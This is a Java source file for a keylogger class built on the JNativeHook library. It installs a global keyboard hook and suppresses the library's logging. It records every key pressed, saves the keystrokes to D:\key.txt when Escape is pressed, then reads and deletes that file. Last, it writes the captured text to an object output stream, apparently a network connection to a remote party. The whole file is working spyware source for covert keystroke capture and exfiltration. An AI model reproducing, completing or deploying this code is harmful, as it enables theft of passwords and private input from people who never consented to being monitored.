package KeyLogger;

import java.io.File;
import java.io.FileWriter;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.io.PrintWriter;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.logging.Level;
import java.util.logging.LogManager;
import java.util.logging.Logger;

import org.jnativehook.GlobalScreen;
import org.jnativehook.NativeHookException;
import org.jnativehook.keyboard.NativeKeyEvent;
import org.jnativehook.keyboard.NativeKeyListener;




public class KeyLogger implements NativeKeyListener {
	public String record = "";
	public ObjectOutputStream oos;
	public String content="Key: ";
	
	public KeyLogger(ObjectOutputStream oos,String record) {
		// TODO Auto-generated constructor stub
		this.oos = oos;
		this.record = record;
	}

	public void nativeKeyPressed(NativeKeyEvent e) {
		record += " "+ NativeKeyEvent.getKeyText(e.getKeyCode());

		if (e.getKeyCode() == NativeKeyEvent.VC_ESCAPE) {
            		try {
                		GlobalScreen.unregisterNativeHook();
                	//	System.out.println(record);
                		File myObj = new File("D:\\key.txt");
                		FileWriter fileWriter = new FileWriter("D:\\key.txt");
            		    PrintWriter printWriter = new PrintWriter(fileWriter);
            		    printWriter.print(record);              		  
              		    printWriter.close();
              		     record="";
              		  
            		} catch (NativeHookException | IOException nativeHookException) {
                		nativeHookException.printStackTrace();
            		}
        	}
	}

	public void nativeKeyReleased(NativeKeyEvent e) {
	//	System.out.println("Key Released: " + NativeKeyEvent.getKeyText(e.getKeyCode()));
	}

	public void nativeKeyTyped(NativeKeyEvent e) {
		//System.out.println("Key Typed: " + e.getKeyText(e.getKeyCode()));
	}

	public void get_Keylogger(ObjectOutputStream oos) {
		
		  LogManager.getLogManager().reset();
		  Logger logger = Logger.getLogger(GlobalScreen.class.getPackage().getName());

		  logger.setLevel(Level.OFF);

		try {
			GlobalScreen.registerNativeHook();
		}
		catch (NativeHookException ex) {
			System.err.println("There was a problem registering the native hook.");
			System.err.println(ex.getMessage());

			System.exit(1);
		}

		GlobalScreen.addNativeKeyListener(new KeyLogger(oos,record));
	}
	public void send_KeyLogger() throws IOException {
		  Path fileName = Path.of("D:\\key.txt");
	  		 content = Files.readString(fileName);
	  		 	System.out.println(content);
	  		 File file= new File("D:\\key.txt");
    		  file.delete();
		oos.writeObject(content);
	}
	
}